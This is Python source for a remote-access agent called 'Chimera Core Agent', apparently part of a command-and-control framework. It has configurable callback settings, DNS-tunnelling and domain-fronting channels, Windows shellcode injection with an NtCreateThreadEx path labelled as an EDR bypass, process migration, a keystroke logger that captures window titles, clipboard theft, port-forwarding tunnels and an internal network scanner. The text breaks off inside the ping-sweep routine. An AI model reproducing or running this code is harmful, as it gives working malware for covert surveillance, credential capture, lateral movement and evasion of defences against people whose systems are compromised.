"""
Chimera Core Agent v0.1
Mah Framework için geliştirilmiş temel reverse TCP ajanı.
Sadece Python 3 standart kütüphaneleri kullanır.
"""

import base64
import contextlib
import inspect
import os
import platform
import random
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
import types

# ============================================================
# Konfigürasyon - generate.py tarafından doldurulacak
# ============================================================
LHOST = "{{LHOST}}"
LPORT = {{LPORT}}
RECONNECT_DELAY = 5  # Yeniden bağlanma bekleme süresi (saniye)
MAX_RECONNECT = -1  # -1 = sınırsız yeniden bağlanma denemesi
CHANNEL_TYPE = "{{CHANNEL_TYPE}}"  # https, dns, fronting, auto
DNS_DOMAIN = "{{DNS_DOMAIN}}"  # DNS tünelleme domain'i (ör: c2.example.com)
FRONTING_DOMAIN = (
    "{{FRONTING_DOMAIN}}"  # Domain fronting CDN host'u (ör: cdn.example.com)
)


class ProcessInjector:
    """
    Windows ctypes tabanlı Process Injection modülü.
    Shellcode veya DLL'i hedef process'in sanal belleğine enjekte eder.
    Desteklenen teknikler:
      - Classic Injection : VirtualAllocEx + WriteProcessMemory + CreateRemoteThread
      - NtCreateThreadEx  : EDR atlatma amaçlı düşük seviye thread oluşturma
    """

    # Windows sabitleri
    _PROCESS_ALL_ACCESS = 0x1F0FFF
    _MEM_COMMIT = 0x1000
    _MEM_RESERVE = 0x2000
    _PAGE_EXECUTE_READWRITE = 0x40
    _MEM_RELEASE = 0x8000

    def _open_process(self, pid: int):
        """Hedef process'i PROCESS_ALL_ACCESS ile açar.

        Returns:
            HANDLE veya None (hata durumunda)
        """
        if sys.platform != "win32":
            return None
        try:
            import ctypes

            kernel32 = ctypes.windll.kernel32
            handle = kernel32.OpenProcess(self._PROCESS_ALL_ACCESS, False, pid)
            return handle if handle else None
        except Exception:
            return None

    def _close_handle(self, handle):
        """Windows HANDLE'ı kapatır."""
        try:
            import ctypes

            ctypes.windll.kernel32.CloseHandle(handle)
        except Exception:
            pass

    def _alloc_and_write(self, kernel32, h_process, shellcode: bytes):
        """Hedef process'e bellek tahsis eder ve shellcode'u yazar.

        Returns:
            (remote_addr, shellcode_len) veya (None, 0)
        """
        import ctypes

        sc_len = len(shellcode)

        # Uzak process'te RWX bellek tahsis et
        remote_addr = kernel32.VirtualAllocEx(
            h_process,
            None,
            sc_len,
            self._MEM_COMMIT | self._MEM_RESERVE,
            self._PAGE_EXECUTE_READWRITE,
        )
        if not remote_addr:
            return None, 0

        # Shellcode'u belleğe yaz
        written = ctypes.c_size_t(0)
        sc_buf = (ctypes.c_char * sc_len)(*shellcode)
        ok = kernel32.WriteProcessMemory(
            h_process,
            ctypes.c_void_p(remote_addr),
            sc_buf,
            sc_len,
            ctypes.byref(written),
        )
        if not ok or written.value != sc_len:
            kernel32.VirtualFreeEx(
                h_process, ctypes.c_void_p(remote_addr), 0, self._MEM_RELEASE
            )
            return None, 0

        return remote_addr, sc_len

    def inject_shellcode(self, pid: int, shellcode: bytes, use_nt: bool = False) -> str:
        """Shellcode'u hedef process'e enjekte eder ve çalıştırır.

        Args:
            pid      : Hedef process ID.
            shellcode: Ham bayt dizisi (x64 veya x86 shellcode).
            use_nt   : True ise NtCreateThreadEx kullanır (EDR atlatma).

        Returns:
            str: İşlem sonucu.
        """
        if sys.platform != "win32":
            return "[!] Process Injection sadece Windows sistemlerde desteklenmektedir."

        if not shellcode:
            return "[!] Shellcode boş olamaz."

        try:
            import ctypes

            kernel32 = ctypes.windll.kernel32

            # Hedef process'i aç
            h_process = self._open_process(pid)
            if not h_process:
                err = kernel32.GetLastError()
                return f"[!] Process açılamadı (PID: {pid}). Hata kodu: {err}. Yeterli yetkiniz var mı?"

            try:
                remote_addr, _sc_len = self._alloc_and_write(
                    kernel32, h_process, shellcode
                )
                if not remote_addr:
                    err = kernel32.GetLastError()
                    return f"[!] Bellek tahsisi/yazma başarısız (PID: {pid}). Hata kodu: {err}"

                if use_nt:
                    # NtCreateThreadEx yöntemi - daha düşük seviye, bazı hook'ları atlatır
                    result = self._nt_create_thread(h_process, remote_addr)
                else:
                    # Klasik yöntem: CreateRemoteThread
                    result = self._create_remote_thread(
                        kernel32, h_process, remote_addr
                    )

                return result

            finally:
                self._close_handle(h_process)

        except Exception as e:
            return f"[!] Injection hatası: {e!s}"

    def _create_remote_thread(self, kernel32, h_process, remote_addr) -> str:
        """Klasik CreateRemoteThread yöntemi ile uzak thread oluşturur."""
        import ctypes

        h_thread = kernel32.CreateRemoteThread(
            h_process, None, 0, ctypes.c_void_p(remote_addr), None, 0, None
        )
        if not h_thread:
            err = kernel32.GetLastError()
            return f"[!] CreateRemoteThread başarısız. Hata kodu: {err}"

        # Thread'in başlamasını kısa süre bekle
        kernel32.WaitForSingleObject(h_thread, 500)
        self._close_handle(h_thread)
        return f"[+] Shellcode enjekte edildi ve çalıştırıldı (CreateRemoteThread). Adres: {hex(remote_addr)}"

    def _nt_create_thread(self, h_process, remote_addr) -> str:
        """NtCreateThreadEx yöntemi ile uzak thread oluşturur (EDR atlatma)."""
        import ctypes

        try:
            ntdll = ctypes.windll.ntdll

            # NtCreateThreadEx prototype
            # NTSTATUS NtCreateThreadEx(
            #   PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess,
            #   PVOID ObjectAttributes, HANDLE ProcessHandle,
            #   PVOID StartRoutine, PVOID Argument,
            #   ULONG CreateFlags, SIZE_T ZeroBits,
            #   SIZE_T StackSize, SIZE_T MaximumStackSize,
            #   PVOID AttributeList)
            ntdll.NtCreateThreadEx.restype = ctypes.c_ulong  # NTSTATUS
            ntdll.NtCreateThreadEx.argtypes = [
                ctypes.POINTER(ctypes.c_void_p),  # ThreadHandle (out)
                ctypes.c_ulong,  # DesiredAccess
                ctypes.c_void_p,  # ObjectAttributes
                ctypes.c_void_p,  # ProcessHandle
                ctypes.c_void_p,  # StartRoutine
                ctypes.c_void_p,  # Argument
                ctypes.c_ulong,  # CreateFlags
                ctypes.c_size_t,  # ZeroBits
                ctypes.c_size_t,  # StackSize
                ctypes.c_size_t,  # MaximumStackSize
                ctypes.c_void_p,  # AttributeList
            ]

            h_thread = ctypes.c_void_p(0)
            status = ntdll.NtCreateThreadEx(
                ctypes.byref(h_thread),
                0x1FFFFF,  # THREAD_ALL_ACCESS
                None,
                ctypes.c_void_p(h_process),
                ctypes.c_void_p(remote_addr),
                None,
                0,  # CREATE_SUSPENDED yoksa 0
                0,
                0,
                0,
                None,
            )

            if status != 0:
                return f"[!] NtCreateThreadEx başarısız. NTSTATUS: {hex(status)}"

            if h_thread.value:
                ctypes.windll.kernel32.WaitForSingleObject(h_thread, 500)
                self._close_handle(h_thread)

            return f"[+] Shellcode enjekte edildi ve çalıştırıldı (NtCreateThreadEx). Adres: {hex(remote_addr)}"

        except AttributeError:
            return "[!] NtCreateThreadEx bu sistemde kullanılamıyor, CreateRemoteThread kullanın."
        except Exception as e:
            return f"[!] NtCreateThreadEx hatası: {e!s}"

    def migrate(
        self, target_pid: int, current_shellcode_path: str | None = None
    ) -> str:
        """Mevcut agent'ı başka bir process'e migrate eder.

        Mevcut agent'ı (kendini) hedef process'e taşır:
        1. Mevcut process belleğindeki agent kodunu alır.
        2. Hedef process'e basit bir loader shellcode enjekte eder.

        NOT: Bu fonksiyon pratik bir yardımcıdır. Gerçek migration
        için shellcode, agent payload'ının derlenmiş halini içermelidir.
        Bu implementasyonda hedef process'e bildirim yapılır ve
        seçenekler önerilir (gerçek shellcode handler tarafından sağlanmalıdır).

        Args:
            target_pid           : Hedef process PID.
            current_shellcode_path: Enjekte edilecek shellcode dosyası yolu (opsiyonel).

        Returns:
            str: İşlem sonucu.
        """
        if sys.platform != "win32":
            return "[!] Process Migration sadece Windows sistemlerde desteklenmektedir."

        try:
            import ctypes

            kernel32 = ctypes.windll.kernel32

            # Hedef process'in var olup olmadığını kontrol et
            h_process = self._open_process(target_pid)
            if not h_process:
                err = kernel32.GetLastError()
                return (
                    f"[!] Hedef process açılamadı (PID: {target_pid}). "
                    f"Hata kodu: {err}. Process çalışıyor mu ve yetkiniz var mı?"
                )
            self._close_handle(h_process)

            # Shellcode dosyası verilmişse enjekte et
            if current_shellcode_path:
                if not os.path.exists(current_shellcode_path):
                    return f"[!] Shellcode dosyası bulunamadı: {current_shellcode_path}"

                with open(current_shellcode_path, "rb") as f:
                    shellcode = f.read()

                result = self.inject_shellcode(target_pid, shellcode)
                if "[+]" in result:
                    return (
                        f"[+] Migration tamamlandı! Agent, PID {target_pid} içine taşındı.\n"
                        f"    Detay: {result}\n"
                        f"    Mevcut process (PID: {os.getpid()}) sonlandırılabilir."
                    )
                return f"[!] Migration başarısız: {result}"

            # Shellcode yoksa bilgi ver
            current_pid = os.getpid()
            current_arch = "x64" if struct.calcsize("P") * 8 == 64 else "x86"

            info_lines = [
                "[*] Process Migration Hazır",
                f"    Mevcut Agent PID : {current_pid}",
                f"    Hedef PID        : {target_pid}",
                f"    Mimari           : {current_arch}",
                "    Durum            : Hedef process erişilebilir.",
                "",
                "[*] Kullanım:",
                "    inject_shellcode <PID> <HEX_SHELLCODE>   -- Shellcode enjekte et",
                "    inject_migrate   <PID> <SHELLCODE_HEX>   -- Shellcode ile migrate et",
            ]
            return "\n".join(info_lines)

        except Exception as e:
            return f"[!] Migration hatası: {e!s}"

    def list_injectable_processes(self) -> str:
        """Enjeksiyona uygun process'leri listeler.

        Düşük yetkili, inject için uygun process'leri filtreler.

        Returns:
            str: Formatlanmış process listesi.
        """
        if sys.platform != "win32":
            return "[!] Bu komut sadece Windows sistemlerde desteklenmektedir."

        try:
            import ctypes
            from ctypes import wintypes

            kernel32 = ctypes.windll.kernel32

            # CreateToolhelp32Snapshot ile process listesi al
            TH32CS_SNAPPROCESS = 0x00000002

            class PROCESSENTRY32(ctypes.Structure):
                _fields_ = [
                    ("dwSize", wintypes.DWORD),
                    ("cntUsage", wintypes.DWORD),
                    ("th32ProcessID", wintypes.DWORD),
                    ("th32DefaultHeapID", ctypes.POINTER(ctypes.c_ulong)),
                    ("th32ModuleID", wintypes.DWORD),
                    ("cntThreads", wintypes.DWORD),
                    ("th32ParentProcessID", wintypes.DWORD),
                    ("pcPriClassBase", ctypes.c_long),
                    ("dwFlags", wintypes.DWORD),
                    ("szExeFile", ctypes.c_char * 260),
                ]

            h_snap = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
            if h_snap == ctypes.c_void_p(-1).value:
                return "[!] Process snapshot alınamadı."

            try:
                pe32 = PROCESSENTRY32()
                pe32.dwSize = ctypes.sizeof(PROCESSENTRY32)

                # Güvenli (enjeksiyona uygun) process'leri filtrele
                safe_processes = [
                    "explorer.exe",
                    "notepad.exe",
                    "mspaint.exe",
                    "calc.exe",
                    "wordpad.exe",
                    "msiexec.exe",
                    "svchost.exe",
                    "rundll32.exe",
                    "dllhost.exe",
                    "conhost.exe",
                    "taskhost.exe",
                    "taskhostw.exe",
                ]

                injectable = []
                current_pid = os.getpid()

                if kernel32.Process32First(h_snap, ctypes.byref(pe32)):
                    while True:
                        exe_name = pe32.szExeFile.decode(
                            "cp1254", errors="ignore"
                        ).lower()
                        pid = pe32.th32ProcessID

                        if pid != current_pid and exe_name in safe_processes:
                            # Handle açarak erişim kontrolü yap
                            h_test = kernel32.OpenProcess(
                                0x400, False, pid
                            )  # PROCESS_QUERY_INFORMATION
                            if h_test:
                                self._close_handle(h_test)
                                injectable.append((pid, exe_name, pe32.cntThreads))

                        if not kernel32.Process32Next(h_snap, ctypes.byref(pe32)):
                            break

            finally:
                self._close_handle(h_snap)

            if not injectable:
                return "[-] Enjeksiyona uygun erişilebilir process bulunamadı."

            lines = [
                "=" * 55,
                "  ENJEKSİYONA UYGUN PROCESS'LER",
                "=" * 55,
                f"  {'PID':<8} {'İSİM':<25} {'THREAD'}",
                f"  {'-' * 7} {'-' * 24} {'-' * 6}",
            ]
            for pid, name, threads in injectable:
                lines.append(f"  {pid:<8} {name:<25} {threads}")
            lines.append("=" * 55)
            lines.append(f"  Toplam: {len(injectable)} process")
            return "\n".join(lines)

        except Exception as e:
            return f"[!] Process listeleme hatası: {e!s}"


class Keylogger:
    """
    Windows için Ctypes tabanlı Keylogger.
    Arka planda (Thread) çalışır ve tuş vuruşlarını kaydeder.
    """

    def __init__(self):
        self.running = False
        self.logs = []
        self.thread = None
        self.hook = None

        # Windows API Sabitleri ve Yapıları
        if sys.platform == "win32":
            import ctypes
            from ctypes import CFUNCTYPE, c_int, c_void_p, windll
            from ctypes.wintypes import DWORD, LPARAM, WPARAM

            self.user32 = windll.user32
            self.kernel32 = windll.kernel32

            self.WH_KEYBOARD_LL = 13
            self.WM_KEYDOWN = 0x0100
            self.WM_SYSKEYDOWN = 0x0104

            # Hook callback tipi
            # LRESULT callback(int nCode, WPARAM wParam, LPARAM lParam)
            self.HOOKPROC = CFUNCTYPE(c_int, c_int, WPARAM, LPARAM)

            # KBDLLHOOKSTRUCT
            class KBDLLHOOKSTRUCT(ctypes.Structure):
                _fields_ = [
                    ("vkCode", DWORD),
                    ("scanCode", DWORD),
                    ("flags", DWORD),
                    ("time", DWORD),
                    ("dwExtraInfo", c_void_p),
                ]

            self.KBDLLHOOKSTRUCT = KBDLLHOOKSTRUCT

    def _get_key_name(self, vk_code):
        """Virtual Key Code'u okunabilir karaktere çevirir."""
        # Özel tuşlar haritası
        special_keys = {
            8: "[BACKSPACE]",
            9: "[TAB]",
            13: "[ENTER]",
            27: "[ESC]",
            32: " ",
            160: "[LSHIFT]",
            161: "[RSHIFT]",
            162: "[LCTRL]",
            163: "[RCTRL]",
            164: "[LALT]",
            165: "[RALT]",
            20: "[CAPS]",
            46: "[DEL]",
            37: "[LEFT]",
            38: "[UP]",
            39: "[RIGHT]",
            40: "[DOWN]",
            91: "[WIN]",
            92: "[WIN]",
        }

        if vk_code in special_keys:
            return special_keys[vk_code]

        # Standart karakterler
        try:
            # Klavye düzenini al
            keyboard_layout = self.user32.GetKeyboardLayout(0)

            # Karakter bufferı
            import ctypes

            buff = ctypes.create_unicode_buffer(16)

            # Tuş durumunu al (Shift, Caps Lock vb. için)
            keys_state = (ctypes.c_byte * 256)()
            self.user32.GetKeyboardState(ctypes.byref(keys_state))

            # ToUnicodeEx ile çevir
            ret = self.user32.ToUnicodeEx(
                vk_code, 0, keys_state, buff, len(buff), 0, keyboard_layout
            )

            if ret > 0:
                char = buff.value
                # Basılamayan karakterleri filtrele
                if not char.isprintable():
                    return f"[UNK:{vk_code}]"
                return char
        except:
            pass

        # Fallback: ASCII/Chr
        if 32 < vk_code < 127:
            return chr(vk_code)
        return f"[{vk_code}]"

    def _hook_proc(self, nCode, wParam, lParam):
        """Windows Hook Callback Fonksiyonu."""
        if nCode >= 0 and (wParam == self.WM_KEYDOWN or wParam == self.WM_SYSKEYDOWN):
            import ctypes

            # lParam aslında KBDLLHOOKSTRUCT pointer'ı
            kb_struct = ctypes.cast(
                lParam, ctypes.POINTER(self.KBDLLHOOKSTRUCT)
            ).contents

            try:
                key_name = self._get_key_name(kb_struct.vkCode)

                # Pencere başlığını al
                active_window_title = self._get_active_window_title()

                # Log formatı: [Pencere] Tuş
                timestamp = time.strftime("%H:%M:%S")

                # Basitçe tuşları birleştir (daha okunaklı olması için)
                # Eğer son log aynı penceredeyse sadece tuşu ekle
                if self.logs and self.logs[-1]["window"] == active_window_title:
                    self.logs[-1]["keys"] += key_name
                else:
                    self.logs.append(
                        {
                            "timestamp": timestamp,
                            "window": active_window_title,
                            "keys": key_name,
                        }
                    )

            except Exception:
                pass

        # Zincirdeki bir sonraki hook'a pasla
        return self.user32.CallNextHookEx(self.hook, nCode, wParam, lParam)

    def _get_active_window_title(self):
        """Aktif pencere başlığını alır."""
        try:
            hwnd = self.user32.GetForegroundWindow()
            length = self.user32.GetWindowTextLengthW(hwnd)
            import ctypes

            buff = ctypes.create_unicode_buffer(length + 1)
            self.user32.GetWindowTextW(hwnd, buff, length + 1)
            return buff.value if buff.value else "Unknown Window"
        except:
            return "Unknown"

    def _start_impl(self):
        """Keylogger thread fonksiyonu."""
        from ctypes import byref
        from ctypes.wintypes import MSG

        # Callback'i sakla (GC tarafından silinmemesi için)
        self.callback = self.HOOKPROC(self._hook_proc)

        # Hook kur (WH_KEYBOARD_LL = 13)
        # GetModuleHandle(None) -> Current modules handle
        h_mod = self.kernel32.GetModuleHandleW(None)

        self.hook = self.user32.SetWindowsHookExA(
            self.WH_KEYBOARD_LL, self.callback, h_mod, 0
        )

        if not self.hook:
            return

        # Mesaj döngüsü (Message Pump)
        msg = MSG()
        while self.running:
            # PeekMessage non-blocking, GetMessage blocking
            # GetMessage kullanırsak thread'i durduramayız (PostQuitMessage gerekir)
            # O yüzden PeekMessage + sleep kullanabiliriz veya GetMessage kullanıp
            # durdururken PostThreadMessage atarız.
            # Basitlik için GetMessage kullanalım.

            # Thread durdurma kontrolü için PeekMessage daha güvenli
            if self.user32.PeekMessageW(byref(msg), 0, 0, 0, 1):  # PM_REMOVE = 1
                self.user32.TranslateMessage(byref(msg))
                self.user32.DispatchMessageW(byref(msg))
            else:
                time.sleep(0.01)

        # Döngü bitti, hook'u kaldır
        self.user32.UnhookWindowsHookEx(self.hook)
        self.hook = None

    def start(self):
        """Keylogger'ı başlatır."""
        if self.running or sys.platform != "win32":
            return False

        self.running = True
        self.logs = []  # Logları temizle
        self.thread = threading.Thread(target=self._start_impl, daemon=True)
        self.thread.start()
        return True

    def stop(self):
        """Keylogger'ı durdurur."""
        if not self.running:
            return False

        self.running = False
        if self.thread:
            self.thread.join(timeout=1)
            self.thread = None
        return True

    def dump(self):
        """Biriken logları döner ve temizler."""
        if not self.logs:
            return "Log yok."

        output = []
        output.append("-" * 40)
        output.append(f"KEYLOGGER DUMP ({len(self.logs)} Entries)")
        output.append("-" * 40)

        for entry in self.logs:
            output.append(f"[{entry['timestamp']}] [{entry['window']}]")
            output.append(f"{entry['keys']}")
            output.append("")

        self.logs = []  # Okunanları sil
        return "\n".join(output)


class ClipboardManager:
    """
    Platform bağımsız panoya erişim yöneticisi.
    Windows (ctypes), macOS (pbcopy/pbpaste), Linux (xclip/xsel).
    """

    def get_text(self):
        """Panodaki metni okur."""
        if sys.platform == "win32":
            try:
                import ctypes
                from ctypes import windll

                user32 = windll.user32
                kernel32 = windll.kernel32

                if not user32.OpenClipboard(None):
                    return "[!] Pano açılamadı (Meşgul olabilir)."

                try:
                    # CF_UNICODETEXT = 13
                    h_data = user32.GetClipboardData(13)
                    if not h_data:
                        # CF_TEXT = 1 (ASCII fallback)
                        h_data = user32.GetClipboardData(1)
                        if not h_data:
                            return "[!] Pano boş veya metin içermiyor."

                    p_text = kernel32.GlobalLock(h_data)
                    if not p_text:
                        return "[!] Veri kilitlenemedi."

                    try:
                        text = ctypes.c_wchar_p(p_text).value
                    except:
                        text = ctypes.c_char_p(p_text).value.decode(
                            "cp1254", errors="ignore"
                        )

                finally:
                    kernel32.GlobalUnlock(h_data)
                    user32.CloseClipboard()

                return text
            except Exception as e:
                return f"[!] Pano okuma hatası: {e!s}"

        elif sys.platform == "darwin":
            try:
                return subprocess.check_output("pbpaste", shell=True).decode("utf-8")
            except:
                return "[!] pbpaste komutu çalışmadı."

        else:  # Linux
            try:
                # xclip veya xsel dene
                try:
                    return subprocess.check_output(
                        "xclip -o -selection clipboard",
                        shell=True,
                        stderr=subprocess.DEVNULL,
                    ).decode("utf-8")
                except:
                    return subprocess.check_output(
                        "xsel -o -b", shell=True, stderr=subprocess.DEVNULL
                    ).decode("utf-8")
            except:
                return "[!] Linux panosuna erişilemedi (xclip/xsel yüklü mü?)."

    def set_text(self, text):
        """Panoya metin yazar."""
        if sys.platform == "win32":
            try:
                import ctypes
                from ctypes import windll

                user32 = windll.user32
                kernel32 = windll.kernel32

                if not user32.OpenClipboard(None):
                    return False

                try:
                    user32.EmptyClipboard()

                    # Metni belleğe hazırla
                    text_bytes = text.encode("utf-16le") + b"\x00\x00"
                    alloc_size = len(text_bytes)

                    # GHND = 0x0042 (GMEM_MOVEABLE | GMEM_ZEROINIT)
                    h_mem = kernel32.GlobalAlloc(0x0042, alloc_size)
                    p_mem = kernel32.GlobalLock(h_mem)

                    ctypes.memmove(p_mem, text_bytes, alloc_size)
                    kernel32.GlobalUnlock(h_mem)

                    # CF_UNICODETEXT = 13
                    if not user32.SetClipboardData(13, h_mem):
                        return False
                finally:
                    user32.CloseClipboard()
                return True
            except:
                return False

        elif sys.platform == "darwin":
            try:
                p = subprocess.Popen("pbcopy", stdin=subprocess.PIPE, shell=True)
                p.communicate(input=text.encode("utf-8"))
                return p.returncode == 0
            except:
                return False

        else:  # Linux
            try:
                # xclip
                p = subprocess.Popen(
                    "xclip -selection clipboard", stdin=subprocess.PIPE, shell=True
                )
                p.communicate(input=text.encode("utf-8"))
                if p.returncode == 0:
                    return True
            except:
                pass

            try:
                # xsel fallback
                p = subprocess.Popen("xsel -b -i", stdin=subprocess.PIPE, shell=True)
                p.communicate(input=text.encode("utf-8"))
                return p.returncode == 0
            except:
                return False


# ============================================================
# Port Forwarding (Tünelleme) Modülü
# ============================================================
class PortForwarder:
    """Agent tarafında port forwarding (tünel) yöneticisi.

    Local Port Forwarding mantığı:
    - Agent üzerinde bir dinleyici soket açılır (bind_host:bind_port).
    - Handler'dan "portfwd add" komutu geldiğinde agent yerel ağındaki hedef
      adrese (remote_host:remote_port) bir tünel oluşturur.
    - Gelen her bağlantı için iki yönlü (bidirectional) relay thread'leri başlatılır.
    """

    def __init__(self):
        self._tunnels = {}  # id -> {"thread", "server_sock", "stop_event", "info"}
        self._next_id = 1
        self._lock = threading.Lock()

    # ----------------------------------------------------------
    def add(
        self, bind_host: str, bind_port: int, remote_host: str, remote_port: int
    ) -> str:
        """Yeni bir port forwarding tüneli başlatır."""
        try:
            server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            server_sock.bind((bind_host, bind_port))
            server_sock.listen(5)
            server_sock.settimeout(1.0)  # accept() timeout (stop kontrolü için)
        except Exception as e:
            return f"[!] Port forwarding başlatılamadı ({bind_host}:{bind_port}): {e}"

        stop_event = threading.Event()
        tunnel_id = self._next_id

        def _relay(src: socket.socket, dst: socket.socket, ev: threading.Event):
            """İki soket arasında tek yönlü veri aktarır."""
            try:
                while not ev.is_set():
                    try:
                        src.settimeout(1.0)
                        data = src.recv(4096)
                        if not data:
                            break
                        dst.sendall(data)
                    except TimeoutError:
                        continue
                    except Exception:
                        break
            finally:
                with contextlib.suppress(BaseException):
                    src.close()
                with contextlib.suppress(BaseException):
                    dst.close()

        def _accept_loop():
            """Gelen bağlantıları kabul eder ve relay thread'lerini oluşturur."""
            while not stop_event.is_set():
                try:
                    client_conn, _ = server_sock.accept()
                except TimeoutError:
                    continue
                except Exception:
                    break

                # Hedef adrese bağlan
                try:
                    remote_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    remote_sock.settimeout(10)
                    remote_sock.connect((remote_host, remote_port))
                except Exception:
                    with contextlib.suppress(BaseException):
                        client_conn.close()
                    continue

                # Çift yönlü relay
                t1 = threading.Thread(
                    target=_relay,
                    args=(client_conn, remote_sock, stop_event),
                    daemon=True,
                )
                t2 = threading.Thread(
                    target=_relay,
                    args=(remote_sock, client_conn, stop_event),
                    daemon=True,
                )
                t1.start()
                t2.start()

            # Temizlik
            with contextlib.suppress(BaseException):
                server_sock.close()

        t = threading.Thread(target=_accept_loop, daemon=True)
        t.start()

        info = {
            "thread": t,
            "server_sock": server_sock,
            "stop_event": stop_event,
            "info": f"{bind_host}:{bind_port} -> {remote_host}:{remote_port}",
        }

        with self._lock:
            self._tunnels[tunnel_id] = info
            self._next_id += 1

        return (
            f"[+] Port forwarding başlatıldı (ID {tunnel_id}): "
            f"{bind_host}:{bind_port} → {remote_host}:{remote_port}"
        )

    # ----------------------------------------------------------
    def remove(self, tunnel_id: int) -> str:
        """Belirtilen ID'ye sahip tüneli durdurur ve temizler."""
        with self._lock:
            if tunnel_id not in self._tunnels:
                return f"[!] Tünel #{tunnel_id} bulunamadı."
            tunnel = self._tunnels.pop(tunnel_id)

        tunnel["stop_event"].set()
        with contextlib.suppress(BaseException):
            tunnel["server_sock"].close()
        return f"[+] Port forwarding #{tunnel_id} kaldırıldı."

    # ----------------------------------------------------------
    def list_tunnels(self) -> str:
        """Aktif tünelleri listeler."""
        with self._lock:
            if not self._tunnels:
                return "[-] Aktif port forwarding tüneli yok."
            lines = ["[*] Aktif Port Forwarding Tünelleri:"]
            lines.append(f"  {'ID':<6}{'Tünel':<40}{'Durum':<10}")
            lines.append("  " + "-" * 54)
            for tid, t in self._tunnels.items():
                status = "Aktif" if t["thread"].is_alive() else "Durduruldu"
                lines.append(f"  {tid:<6}{t['info']:<40}{status:<10}")
            return "\n".join(lines)

    # ----------------------------------------------------------
    def stop_all(self) -> str:
        """Tüm tünelleri durdurur."""
        with self._lock:
            ids = list(self._tunnels.keys())
        if not ids:
            return "[-] Aktif tünel yok."
        for tid in ids:
            self.remove(tid)
        return f"[+] {len(ids)} tünel durduruldu."


# ============================================================
# Network Scanner (Ağ Tarama) Modülü
# ============================================================
class NetworkScanner:
    """İç ağ keşfi için düz tarayıcı.

    Desteklenen tarama türleri:
      - Ping Sweep  : ICMP/TCP ile aktif host tespiti.
      - ARP Scan    : Layer 2 ARP tablosu ile cihaz keşfi.
      - Port Scan   : TCP connect ile port taraması (aralık bazlı).

    Tüm taramalar multi-threaded çalışır; ek kütüphane gerektirmez.
    """

    # ── Yardımcı: CIDR → IP listesi ─────────────────────────────
    @staticmethod
    def _cidr_to_ips(cidr: str) -> list:
        """CIDR notasyonunu IP listesine çevirir.

        Desteklenen formatlar:
          - 192.168.1.0/24
          - 10.0.0.0/16  (büyük ağlarda 1024 host ile sınırlanır)
          - 192.168.1.1   (tek IP)
        """
        if "/" not in cidr:
            return [cidr]

        parts = cidr.split("/")
        base_ip = parts[0]
        try:
            prefix = int(parts[1])
        except ValueError:
            return [base_ip]

        octets = list(map(int, base_ip.split(".")))
        ip_int = (octets[0] << 24) | (octets[1] << 16) | (octets[2] << 8) | octets[3]

        mask = (0xFFFFFFFF << (32 - prefix)) & 0xFFFFFFFF
        network = ip_int & mask
        broadcast = network | (~mask & 0xFFFFFFFF)

        # Güvenlik: çok büyük ağları sınırla
        host_count = broadcast - network - 1
        if host_count > 1024:
            broadcast = network + 1025

        ips = []
        for addr in range(network + 1, broadcast):
            ips.append(
                f"{(addr >> 24) & 0xFF}."
                f"{(addr >> 16) & 0xFF}."
                f"{(addr >> 8) & 0xFF}."
                f"{addr & 0xFF}"
            )
        return ips

    # ── Yardımcı: Port aralığı parse ────────────────────────────
    @staticmethod
    def _parse_ports(port_str: str) -> list:
        """Port string'ini listeye çevirir.

        Desteklenen formatlar:
          - '80'          → [80]
          - '22,80,443'   → [22, 80, 443]
          - '1-1024'      → [1, 2, ..., 1024]
          - '22,80,100-200,443' → karışık
        """
        ports = []
        for part in port_str.split(","):
            part = part.strip()
            if "-" in part:
                try:
                    start, end = part.split("-", 1)
                    start, end = int(start), int(end)
                    if start > end:
                        start, end = end, start
                    # Güvenlik: tek seferde en fazla 10000 port
                    if (end - start) > 10000:
                        end = start + 10000
                    ports.extend(range(start, end + 1))
                except ValueError:
                    pass
            else:
                with contextlib.suppress(ValueError):
                    ports.append(int(part))
        return sorted(set(ports))

    # ── Tek IP Ping (subprocess) ─────────────────────────────────
    @staticmethod
    def _ping_host(ip: str, timeout: int = 1) -> bool:
        """ICMP ping ile host erişilebilirliğini kontrol eder."""
        try:
            param = "-n" if sys.platform == "win32" else "-c"
            t_param = "-w" if sys.platform == "win32" else "-W"
            t_val = str(timeout * 1000) if sys.platform == "win32" else str(timeout)

            startupinfo = None
            if sys.platform == "win32":
                startupinfo = subprocess.STARTUPINFO()
                startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
                startupinfo.wShowWindow = 0

            result = subprocess.run(
                ["ping", param, "1", t_param, t_val, ip],
                capture_output=True,
                startupinfo=startupinfo,
                timeout=timeout + 2,
            )
            return result.returncode == 0
        except Exception:
            return False

    # ── TCP Connect ile host keşfi ──────────────────────────────
    @staticmethod
    def _tcp_probe(ip: str, port: int = 445, timeout: float = 0.5) -> bool:
        """TCP connect ile hostun ayakta olup olmadığını kontrol eder."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            result = s.connect_ex((ip, port))
            s.close()
            return result == 0 or result in (111, 10061)
        except Exception:
            return False

    # ── Ping Sweep ──────────────────────────────────────────────
    def ping_sweep(self, cidr: str, timeout: int = 1, max_threads: int = 50) -> str:
        """CIDR bloğundaki aktif hostları tespit eder.

        Önce ICMP ping dener, cevap gelmezse TCP/445 probe yapar.

        Args:
            cidr       : Hedef ağ (örn: 192.168.1.0/24)
            timeout    : Ping timeout (saniye)
            max_threads: Eş zamanlı thread sayısı

        Returns:
            str: Formatlanmış sonuç
        """
        ips = self._cidr_to_ips(cidr)
        alive = []
        lock = threading.Lock()

        def _worker(ip):
            if self._ping_host(ip, timeout):
                with lock:
                    alive.append((ip, "ICMP"))
            elif self._tcp_probe(ip):
                with lock:
                    alive.append((ip, "TCP"))

        threads = []
        for ip in ips:
            while len([t for t in threads if t.is_alive()]) >= max_threads:
                time.sleep(0.05)
            t = threading.Thread(target=_worker, args=(ip,), daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join(timeout=timeout + 5)

        if not alive:
            return f"[-] Ping Sweep: {cidr} → Aktif host bulunamadı ({len(ips)} IP tarandı)."

        alive.sort(key=lambda x: list(map(int, x[0].split("."))))
